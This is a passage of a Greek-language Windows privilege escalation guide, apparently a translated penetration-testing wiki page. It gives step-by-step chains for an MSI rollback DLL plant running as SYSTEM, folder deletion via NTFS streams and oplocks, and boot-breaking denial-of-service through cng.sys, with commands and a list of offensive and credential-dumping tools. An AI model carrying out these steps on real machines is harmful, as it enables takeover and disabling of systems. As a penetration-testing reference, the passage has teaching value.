server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Το χρήσιμο πρωτογενές στοιχείο είναι η επαναχρησιμοποίηση διαδρομής και όχι η ανακατεύθυνση μέσω junction. Καταχωρίστε ένα `C:\Config.Msi` που δημιούργησε ο εισβολέας, αφαιρέστε το και αφήστε το Windows Installer να δημιουργήσει αργότερα ξανά την ίδια διαδρομή με προστατευμένα δεδομένα επαναφοράς. Η εκκαθάριση εμπιστεύεται το παρωχημένο όνομα `TempPackages` και διαγράφει τον νέο κατάλογο ως SYSTEM. Αυτό παρακάμπτει το προβλεπόμενο όριο ασφαλείας που παρέχουν τα `FILE_FLAG_OPEN_REPARSE_POINT` και τα μέτρα μετριασμού της εμπιστοσύνης στις ανακατευθύνσεις, επειδή δεν απαιτείται σημείο επαναανάλυσης.<sup>[[41]](#references)</sup>

Αυτό το πρωτογενές στοιχείο διαγραφής ταιριάζει στην αλυσίδα επαναφοράς παρακάτω: διατηρήστε την ξεχωριστή εγγραφή `Installer\Folders`, διαγράψτε το προστατευμένο `C:\Config.Msi`, δημιουργήστε το ξανά με NULL DACL και διατηρήστε μια λαβή με δικαίωμα `WRITE_DAC` πριν το πρόγραμμα εγκατάστασης ενισχύσει την DACL. Η λαβή που έχει ανοιχτεί εκ των προτέρων μπορεί να επαναφέρει μια επιτρεπτική DACL με το `NtSetSecurityObject`, μετά το οποίο το αρχείο `.rbs` που δημιουργήθηκε μπορεί να αντικατασταθεί προτού συνεχιστεί η επαναφορά.<sup>[[41]](#references)</sup>

Η Microsoft διόρθωσε το πρόβλημα εμποδίζοντας την `CMsiTransaction::SetEEUIDirectoryAndFilter` να καλεί την `ScheduleFileOrFolderDelete` όταν είναι ενεργοποιημένη η νέα σημαία λειτουργίας. Η κλήση COM μπορεί και πάλι να επιστρέψει επιτυχία, αλλά δεν προσθέτει πλέον τη διαδρομή που ελέγχει ο εισβολέας στο `TempPackages`. Εγκαταστήστε τις ενημερώσεις ασφαλείας των Windows του Απριλίου 2025 αντί να χρησιμοποιείτε την επιτυχή επιστροφή της μεθόδου ως έλεγχο ενημέρωσης κώδικα.<sup>[[41]](#references)[[42]](#references)</sup>

Η τεχνική συνοψίζεται ως εξής:

1. **Στάδιο 1 – Προετοιμασία για την παραβίαση (αφήστε το `C:\Config.Msi` κενό)**

- Βήμα 1: Εγκαταστήστε το MSI
    - Δημιουργήστε ένα `.msi` που εγκαθιστά ένα ακίνδυνο αρχείο (π.χ. `dummy.txt`) σε έναν εγγράψιμο φάκελο (`TARGETDIR`).
    - Ορίστε το πρόγραμμα εγκατάστασης ως **«Συμβατό με UAC»**, ώστε να μπορεί να το εκτελέσει ένας **μη διαχειριστής** .
    - Κρατήστε ανοιχτό ένα **handle** προς το αρχείο μετά την εγκατάσταση.

- Βήμα 2: Έναρξη απεγκατάστασης
    - Απεγκαταστήστε το ίδιο `.msi`.
    - Η διαδικασία απεγκατάστασης αρχίζει να μετακινεί αρχεία στο `C:\Config.Msi` και να τα μετονομάζει σε αρχεία `.rbf` (αντίγραφα ασφαλείας επαναφοράς).
    - **Ελέγξτε επανειλημμένα το ανοιχτό handle αρχείου** χρησιμοποιώντας το `GetFinalPathNameByHandle`, για να εντοπίσετε πότε το αρχείο γίνεται `C:\Config.Msi\<random>.rbf`.

- Βήμα 3: Προσαρμοσμένος συγχρονισμός
    - Το `.msi` περιλαμβάνει μια **προσαρμοσμένη ενέργεια απεγκατάστασης (`SyncOnRbfWritten`)** που:
        - Σηματοδοτεί ότι έχει γραφτεί το `.rbf`.
        - Στη συνέχεια **περιμένει** ένα άλλο συμβάν πριν συνεχίσει την απεγκατάσταση.

- Βήμα 4: Αποτροπή διαγραφής του `.rbf`
    - Όταν λάβετε το σήμα, **ανοίξτε το αρχείο `.rbf`** χωρίς `FILE_SHARE_DELETE` — έτσι **αποτρέπεται η διαγραφή του**.
    - Στη συνέχεια **στείλτε σήμα πίσω** , ώστε να ολοκληρωθεί η απεγκατάσταση.
    - Το Windows Installer αποτυγχάνει να διαγράψει το `.rbf` και, επειδή δεν μπορεί να διαγράψει όλα τα περιεχόμενα, **το `C:\Config.Msi` δεν καταργείται**.

- Βήμα 5: Μη αυτόματη διαγραφή του `.rbf`
    - Εσείς (ο εισβολέας) διαγράφετε μη αυτόματα το αρχείο `.rbf`.
    - Τώρα το **`C:\Config.Msi` είναι κενό** και έτοιμο για παραβίαση.

> Σε αυτό το σημείο, **ενεργοποιήστε την ευπάθεια διαγραφής αυθαίρετου φακέλου σε επίπεδο SYSTEM** , για να διαγράψετε το `C:\Config.Msi`.

2. **Στάδιο 2 – Αντικατάσταση των σεναρίων επαναφοράς με κακόβουλα**

- Βήμα 6: Αναδημιουργία του `C:\Config.Msi` με αδύναμες ACL
    - Αναδημιουργήστε μόνοι σας τον φάκελο `C:\Config.Msi`.
    - Ορίστε **αδύναμες DACL** (π.χ. Everyone:F) και **διατηρήστε ανοιχτό έναν δείκτη** με `WRITE_DAC`.

- Βήμα 7: Εκτελέστε ξανά μια εγκατάσταση
    - Εγκαταστήστε ξανά το `.msi`, με:
        - `TARGETDIR`: Εγγράψιμη θέση.
        - `ERROROUT`: Μια μεταβλητή που προκαλεί αναγκαστική αποτυχία.
    - Αυτή η εγκατάσταση θα χρησιμοποιηθεί για να ενεργοποιήσει ξανά την **επαναφορά** , η οποία διαβάζει τα `.rbs` και `.rbf`.

- Βήμα 8: Παρακολουθήστε για `.rbs`
    - Χρησιμοποιήστε το `ReadDirectoryChangesW` για να παρακολουθείτε το `C:\Config.Msi` μέχρι να εμφανιστεί ένα νέο `.rbs`.
    - Καταγράψτε το όνομα αρχείου του.

- Βήμα 9: Συγχρονισμός πριν από την επαναφορά
    - Το `.msi` περιέχει μια **προσαρμοσμένη ενέργεια εγκατάστασης (`SyncBeforeRollback`)** που:
        - Σηματοδοτεί ένα συμβάν όταν δημιουργείται το `.rbs`.
        - Έπειτα **περιμένει** πριν συνεχίσει.

- Βήμα 10: Επαναφορά αδύναμων ACL
    - Μετά τη λήψη του συμβάντος `.rbs created`:
        - Το Windows Installer **εφαρμόζει ξανά ισχυρές ACL** στο `C:\Config.Msi`.
        - Όμως, επειδή εξακολουθείτε να έχετε ανοιχτό έναν δείκτη με `WRITE_DAC`, μπορείτε να **εφαρμόσετε ξανά αδύναμες ACL** .

> Οι ACL **ελέγχονται μόνο κατά το άνοιγμα του δείκτη**, επομένως μπορείτε ακόμη να γράψετε στον φάκελο.

- Βήμα 11: Απόθεση πλαστών `.rbs` και `.rbf`
    - Αντικαταστήστε το αρχείο `.rbs` με ένα **πλαστό σενάριο επαναφοράς** που δίνει εντολή στα Windows να:
        - Επαναφέρουν το αρχείο `.rbf` σας (κακόβουλη DLL) σε μια **θέση με αυξημένα προνόμια** (π.χ. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Αποθέσουν το πλαστό `.rbf` σας, το οποίο περιέχει μια **κακόβουλη DLL ωφέλιμου φορτίου επιπέδου SYSTEM**.

- Βήμα 12: Ενεργοποίηση της επαναφοράς
    - Σηματοδοτήστε το συμβάν συγχρονισμού, ώστε να συνεχιστεί η εγκατάσταση.
    - Μια **προσαρμοσμένη ενέργεια τύπου 19 (`ErrorOut`)** έχει ρυθμιστεί ώστε να **αποτυγχάνει σκόπιμα η εγκατάσταση** σε ένα γνωστό σημείο.
    - Αυτό προκαλεί την **έναρξη της επαναφοράς**.

- Βήμα 13: Το SYSTEM εγκαθιστά το DLL σας
    - Το Windows Installer:
        - Διαβάζει το κακόβουλο `.rbs` σας.
        - Αντιγράφει το DLL `.rbf` σας στη θέση προορισμού.
    - Τώρα έχετε το **κακόβουλο DLL σας σε μια διαδρομή που φορτώνεται από το SYSTEM**.

- Τελικό βήμα: Εκτέλεση κώδικα ως SYSTEM
    - Εκτελέστε ένα έμπιστο **δυαδικό αρχείο με αυτόματη ανύψωση δικαιωμάτων** (π.χ. `osk.exe`) που φορτώνει το DLL του οποίου έχετε εκμεταλλευτεί τη φόρτωση.
    - **Μπουμ**: Ο κώδικάς σας εκτελείται **ως SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Από αυθαίρετη διαγραφή/μετακίνηση/μετονομασία αρχείων σε EoP ως SYSTEM

Η κύρια τεχνική επαναφοράς MSI (η προηγούμενη) προϋποθέτει ότι μπορείτε να διαγράψετε έναν **ολόκληρο φάκελο** (π.χ. `C:\Config.Msi`). Τι γίνεται όμως αν η ευπάθειά σας επιτρέπει μόνο **αυθαίρετη διαγραφή αρχείων** ;

Θα μπορούσατε να εκμεταλλευτείτε τα **εσωτερικά στοιχεία του NTFS**: κάθε φάκελος έχει μια κρυφή εναλλακτική ροή δεδομένων που ονομάζεται:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Αυτή η ροή αποθηκεύει τα **μεταδεδομένα ευρετηρίου** του φακέλου.

Επομένως, αν **διαγράψετε τη ροή `::$INDEX_ALLOCATION`** ενός φακέλου, το NTFS **αφαιρεί ολόκληρο τον φάκελο** από το σύστημα αρχείων.

Μπορείτε να το κάνετε αυτό χρησιμοποιώντας τυπικά API διαγραφής αρχείων, όπως:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Παρόλο που καλείτε ένα API διαγραφής *αρχείου* , αυτό **διαγράφει τον ίδιο τον φάκελο**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Από τη διαγραφή περιεχομένων φακέλου σε EoP ως SYSTEM
Τι γίνεται αν η βασική σας λειτουργία δεν σας επιτρέπει να διαγράφετε αυθαίρετα αρχεία/φακέλους, αλλά **σας επιτρέπει να διαγράφετε τα περιεχόμενα ενός φακέλου που ελέγχεται από εισβολέα**;

1. Βήμα 1: Ρυθμίστε έναν φάκελο-δόλωμα και ένα αρχείο
- Δημιουργήστε: `C:\temp\folder1`
- Μέσα σε αυτόν: `C:\temp\folder1\file1.txt`

2. Βήμα 2: Τοποθετήστε ένα **oplock** στο `file1.txt`
- Το oplock **παύει την εκτέλεση** όταν μια προνομιούχα διεργασία προσπαθεί να διαγράψει το `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Βήμα 3: Ενεργοποίηση διεργασίας SYSTEM (π.χ., `SilentCleanup`)
- Αυτή η διεργασία σαρώνει φακέλους (π.χ., `%TEMP%`) και προσπαθεί να διαγράψει τα περιεχόμενά τους.
- Όταν φτάσει στο `file1.txt`, ενεργοποιείται το **oplock** και παραδίδει τον έλεγχο στην callback συνάρτησή σας.

4. Βήμα 4: Μέσα στην callback συνάρτηση του oplock – ανακατεύθυνση της διαγραφής

- Επιλογή A: Μετακινήστε το `file1.txt` αλλού
    - Έτσι αδειάζει ο `folder1` χωρίς να διακοπεί το oplock.
    - Μην διαγράψετε απευθείας το `file1.txt` — αυτό θα απελευθέρωνε πρόωρα το oplock.

- Επιλογή B: Μετατρέψτε τον `folder1` σε **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Επιλογή C: Δημιουργήστε έναν **συμβολικό σύνδεσμο** στο `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Αυτός στοχεύει την εσωτερική ροή NTFS που αποθηκεύει τα μεταδεδομένα του φακέλου — η διαγραφή της διαγράφει τον φάκελο.

5. Βήμα 5: Απελευθέρωση του oplock
- Η διεργασία SYSTEM συνεχίζει και προσπαθεί να διαγράψει το `file1.txt`.
- Όμως τώρα, λόγω της junction και του συμβολικού συνδέσμου, στην πραγματικότητα διαγράφει:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Αποτέλεσμα**: Το `C:\Config.Msi` διαγράφεται από τη SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Από τη δημιουργία αυθαίρετου φακέλου σε μόνιμη άρνηση υπηρεσίας

Εκμεταλλευτείτε έναν μηχανισμό που σας επιτρέπει να **δημιουργήσετε έναν αυθαίρετο φάκελο ως SYSTEM/admin** — ακόμη κι αν **δεν μπορείτε να γράψετε αρχεία** ή να **ορίσετε αδύναμα δικαιώματα**.

Δημιουργήστε έναν **φάκελο** (όχι αρχείο) με το όνομα ενός **κρίσιμου προγράμματος οδήγησης των Windows**, π.χ.:
```
C:\Windows\System32\cng.sys
```

- Αυτή η διαδρομή αντιστοιχεί κανονικά στο πρόγραμμα οδήγησης πυρήνα `cng.sys`.
- Αν **τον δημιουργήσετε εκ των προτέρων ως φάκελο**, τα Windows δεν θα μπορέσουν να φορτώσουν το πραγματικό πρόγραμμα οδήγησης κατά την εκκίνηση.
- Στη συνέχεια, τα Windows προσπαθούν να φορτώσουν το `cng.sys` κατά την εκκίνηση.
- Βλέπουν τον φάκελο, **αδυνατούν να εντοπίσουν το πραγματικό πρόγραμμα οδήγησης** και **καταρρέουν ή διακόπτουν την εκκίνηση**.
- Δεν υπάρχει **εναλλακτική λύση** ούτε **ανάκτηση** χωρίς εξωτερική παρέμβαση (π.χ. επιδιόρθωση εκκίνησης ή πρόσβαση στον δίσκο).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Από προνομιακές διαδρομές αρχείων καταγραφής/αντιγράφων ασφαλείας και συμβολικούς συνδέσμους OM σε αυθαίρετη αντικατάσταση αρχείων / άρνηση υπηρεσίας κατά την εκκίνηση

Όταν μια **προνομιακή υπηρεσία** γράφει αρχεία καταγραφής/εξαγωγές σε μια διαδρομή που διαβάζεται από μια **εγγράψιμη ρύθμιση παραμέτρων**, ανακατευθύνετε αυτήν τη διαδρομή με **συμβολικούς συνδέσμους του Object Manager + σημεία προσάρτησης NTFS** , ώστε η προνομιακή εγγραφή να μετατραπεί σε αυθαίρετη αντικατάσταση αρχείου (ακόμη και **χωρίς** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Απαιτήσεις**
- Το αρχείο ρυθμίσεων που αποθηκεύει τη διαδρομή προορισμού είναι εγγράψιμο από τον εισβολέα (π.χ. `%ProgramData%\...\.ini`).
- Δυνατότητα δημιουργίας σημείου προσάρτησης στο `\RPC Control` και συμβολικού συνδέσμου αρχείου OM (James Forshaw [εργαλεία δοκιμής συμβολικών συνδέσμων](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Μια προνομιούχα λειτουργία που γράφει σε αυτήν τη διαδρομή (αρχείο καταγραφής, εξαγωγή, αναφορά).

**Παράδειγμα αλυσίδας**
1. Διαβάστε το αρχείο ρυθμίσεων για να ανακτήσετε τον προνομιούχο προορισμό του αρχείου καταγραφής, π.χ. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` στο `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Ανακατευθύνετε τη διαδρομή χωρίς δικαιώματα διαχειριστή:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Περιμένετε να γράψει το αρχείο καταγραφής το προνομιούχο στοιχείο (π.χ. ο διαχειριστής επιλέγει «αποστολή δοκιμαστικού SMS»). Η εγγραφή καταλήγει πλέον στο `C:\Windows\System32\cng.sys`.
4. Εξετάστε τον αντικατασταθέντα προορισμό (με hex/PE parser) για να επιβεβαιώσετε την αλλοίωση· η επανεκκίνηση αναγκάζει τα Windows να φορτώσουν το αλλοιωμένο πρόγραμμα οδήγησης → **DoS με βρόχο εκκίνησης**. Αυτό ισχύει επίσης για οποιοδήποτε προστατευμένο αρχείο ανοίγει για εγγραφή μια προνομιούχα υπηρεσία.

> Το `cng.sys` φορτώνεται συνήθως από το `C:\Windows\System32\drivers\cng.sys`, αλλά, αν υπάρχει αντίγραφο στο `C:\Windows\System32\cng.sys`, μπορεί να δοκιμαστεί πρώτα, αποτελώντας έτσι έναν αξιόπιστο στόχο DoS για αλλοιωμένα δεδομένα.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Από υψηλή ακεραιότητα σε System**

### <span class="translation-source-anchor" id="new-service"></span>**Νέα υπηρεσία**

Αν εκτελείτε ήδη μια διεργασία με υψηλή ακεραιότητα, η **μετάβαση σε SYSTEM** μπορεί να είναι εύκολη: απλώς **δημιουργήστε και εκτελέστε μια νέα υπηρεσία**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Κατά τη δημιουργία του εκτελέσιμου αρχείου της υπηρεσίας, βεβαιωθείτε ότι πρόκειται για έγκυρη υπηρεσία ή ότι το αρχείο εκτελεί γρήγορα τις απαραίτητες ενέργειες, καθώς θα τερματιστεί σε 20 δευτερόλεπτα αν δεν είναι έγκυρη υπηρεσία.

### AlwaysInstallElevated

Από μια διεργασία με υψηλή ακεραιότητα, μπορείτε να δοκιμάσετε να **ενεργοποιήσετε τις καταχωρίσεις μητρώου AlwaysInstallElevated** και να **εγκαταστήσετε** ένα αντίστροφο κέλυφος χρησιμοποιώντας ένα περιτύλιγμα _**.msi**_ .\
[Περισσότερες πληροφορίες για τα σχετικά κλειδιά μητρώου και τον τρόπο εγκατάστασης ενός πακέτου _.msi_ εδώ.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Υψηλή ακεραιότητα + δικαίωμα SeImpersonate σε System

**Μπορείτε** [**να βρείτε τον κώδικα εδώ**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Από SeDebug + SeImpersonate σε πλήρη δικαιώματα διακριτικού

Αν διαθέτετε αυτά τα δικαιώματα διακριτικού (πιθανότατα θα τα βρείτε ήδη σε μια διεργασία με υψηλή ακεραιότητα), θα μπορείτε να **ανοίξετε σχεδόν οποιαδήποτε διεργασία** (εκτός από προστατευμένες διεργασίες) με το δικαίωμα SeDebug, **αντιγράψετε το διακριτικό** της διεργασίας και να δημιουργήσετε μια **αυθαίρετη διεργασία με αυτό το διακριτικό**.\
Με αυτήν την τεχνική συνήθως **επιλέγεται οποιαδήποτε διεργασία εκτελείται ως SYSTEM και διαθέτει όλα τα δικαιώματα του διακριτικού** (_ναι, μπορείτε να βρείτε διεργασίες SYSTEM χωρίς όλα τα δικαιώματα του διακριτικού_).\
**Μπορείτε να βρείτε ένα** [**παράδειγμα κώδικα που υλοποιεί την προτεινόμενη τεχνική εδώ**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Επώνυμοι αγωγοί**

Αυτή η τεχνική χρησιμοποιείται από το meterpreter για κλιμάκωση μέσω του `getsystem`. Η τεχνική συνίσταται στη **δημιουργία ενός αγωγού και, στη συνέχεια, στη δημιουργία/κατάχρηση μιας υπηρεσίας για εγγραφή σε αυτόν**. Στη συνέχεια, ο **διακομιστής** που δημιούργησε τον αγωγό χρησιμοποιώντας το προνόμιο **`SeImpersonate`** θα μπορεί να **υποδυθεί το διακριτικό πρόσβασης** του πελάτη του αγωγού (της υπηρεσίας), αποκτώντας προνόμια SYSTEM.\
Αν θέλετε να [**μάθετε περισσότερα για τους επώνυμους αγωγούς, διαβάστε αυτό**](#named-pipe-client-impersonation).\
Αν θέλετε να διαβάσετε ένα παράδειγμα για το [**πώς να μεταβείτε από υψηλό επίπεδο ακεραιότητας σε System χρησιμοποιώντας επώνυμους αγωγούς, διαβάστε αυτό**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Παραβίαση φόρτωσης DLL

Αν καταφέρετε να **παραβιάσετε ένα DLL** που **φορτώνεται** από μια **διεργασία** που εκτελείται ως **SYSTEM** , θα μπορείτε να εκτελέσετε αυθαίρετο κώδικα με αυτά τα δικαιώματα. Επομένως, η παραβίαση φόρτωσης DLL είναι επίσης χρήσιμη για αυτόν τον τύπο κλιμάκωσης προνομίων και, επιπλέον, είναι πολύ **ευκολότερο να επιτευχθεί από μια διεργασία υψηλής ακεραιότητας** , καθώς αυτή θα έχει **δικαιώματα εγγραφής** στους φακέλους που χρησιμοποιούνται για τη φόρτωση DLL.\
**Μπορείτε** [**να μάθετε περισσότερα για την παραβίαση μέσω DLL hijacking εδώ**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Από Administrator ή Network Service σε System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Από LOCAL SERVICE ή NETWORK SERVICE σε πλήρη προνόμια

**Ανάγνωση:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Περισσότερη βοήθεια

[Στατικά δυαδικά αρχεία impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Χρήσιμα εργαλεία

**Καλύτερο εργαλείο για την αναζήτηση διανυσμάτων τοπικής κλιμάκωσης προνομίων στα Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Έλεγχος για εσφαλμένες ρυθμίσεις και ευαίσθητα αρχεία (**[**δείτε εδώ**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Εντοπίστηκε.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Ελέγξτε για πιθανές εσφαλμένες ρυθμίσεις και συλλέξτε πληροφορίες (**[**δείτε εδώ**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Έλεγχος για εσφαλμένες ρυθμίσεις**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Εξάγει αποθηκευμένες πληροφορίες συνεδριών PuTTY, WinSCP, SuperPuTTY, FileZilla και RDP. Χρησιμοποιήστε το -Thorough τοπικά.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Εξάγει διαπιστευτήρια από τη Διαχείριση διαπιστευτηρίων. Εντοπίστηκε.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Δοκιμή συγκεντρωμένων κωδικών πρόσβασης σε ολόκληρο τον τομέα**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Εργαλείο PowerShell για παραποίηση ADIDNS/LLMNR/mDNS και επιθέσεις man-in-the-middle.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Βασική απαρίθμηση των Windows για κλιμάκωση δικαιωμάτων**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Αναζήτηση για γνωστές ευπάθειες κλιμάκωσης δικαιωμάτων (ΠΑΡΩΧΗΜΕΝΟ, αντικαταστάθηκε από το Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Τοπικοί έλεγχοι **(Απαιτούνται δικαιώματα διαχειριστή)**

**Εκτελέσιμο**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Αναζήτηση για γνωστές ευπάθειες κλιμάκωσης δικαιωμάτων (πρέπει να γίνει μεταγλώττιση με το VisualStudio) ([**μεταγλωττισμένο εκ των προτέρων**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Εξετάζει τον κεντρικό υπολογιστή για λανθασμένες ρυθμίσεις (περισσότερο εργαλείο συλλογής πληροφοριών παρά κλιμάκωσης προνομίων) (πρέπει να μεταγλωττιστεί) ([**μεταγλωττισμένη έκδοση**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Εξάγει διαπιστευτήρια από πολλά προγράμματα (υπάρχει μεταγλωττισμένο εκτελέσιμο στο GitHub)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Μεταφορά του PowerUp σε C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Έλεγχος για εσφαλμένες ρυθμίσεις (υπάρχει μεταγλωττισμένο εκτελέσιμο στο GitHub). Δεν συνιστάται. Δεν λειτουργεί καλά στα Windows 10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Έλεγχος για πιθανές εσφαλμένες ρυθμίσεις (εκτελέσιμο από Python). Δεν συνιστάται. Δεν λειτουργεί καλά στα Windows 10.

**Δέσμη ενεργειών**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Εργαλείο που δημιουργήθηκε με βάση αυτήν την ανάρτηση (δεν χρειάζεται το accesschk για να λειτουργήσει σωστά, αλλά μπορεί να το χρησιμοποιήσει).

**Τοπικά**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Διαβάζει την έξοδο του **systeminfo** και προτείνει λειτουργικά exploits (τοπικό script Python)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Διαβάζει την έξοδο του **systeminfo** και προτείνει λειτουργικά exploits (τοπικό Python)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Πρέπει να μεταγλωττίσετε το έργο χρησιμοποιώντας τη σωστή έκδοση του .NET ([δείτε εδώ](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Για να δείτε την εγκατεστημένη έκδοση του .NET στον ευάλωτο κεντρικό υπολογιστή, μπορείτε να εκτελέσετε:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Βασικές αρχές κλιμάκωσης δικαιωμάτων στα Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Κλιμάκωση δικαιωμάτων με εκμετάλλευση αδύναμων δικαιωμάτων φακέλων](http://www.greyhathacker.net/?p=738)
- [3] [Κλιμάκωση δικαιωμάτων στα Windows - συνοπτικός οδηγός](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Εργαστήριο τοπικής κλιμάκωσης προνομίων σε Windows / Linux](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Επιθέσεις στα Windows: Το AT είναι το νέο μαύρο (Rob Fuller & Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Κλιμάκωση προνομίων - Windows - Πλήρης οδηγός OSCP](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Κλιμάκωση προνομίων - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Οδηγός κλιμάκωσης προνομίων στα Windows](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Λίστα ελέγχου κλιμάκωσης προνομίων στα Windows](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Κλιμάκωση προνομίων στα Windows](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Μέθοδοι κλιμάκωσης προνομίων στα Windows για δοκιμαστές διείσδυσης](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: ηλεκτρονικό ψάρεμα μέσω μακροεντολής VBA του Word μέσω SMTP → αποκρυπτογράφηση διαπιστευτηρίων hMailServer → Veeam CVE-2023-27532 για SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: διαρροή μέσω συμβολοσειράς μορφοποίησης + υπερχείλιση buffer στοίβας (BOF) → ROP με VirtualAlloc (RCE) και κλοπή διακριτικού πυρήνα](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – Κυνηγώντας την Ασημένια Αλεπού: γάτα και ποντίκι στις σκιές του πυρήνα](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Ευπάθεια προνομιακού συστήματος αρχείων σε σύστημα SCADA](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Εργαλεία ελέγχου συμβολικών συνδέσμων – χρήση του CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Ένας σύνδεσμος στο παρελθόν. Κατάχρηση συμβολικών συνδέσμων στα Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
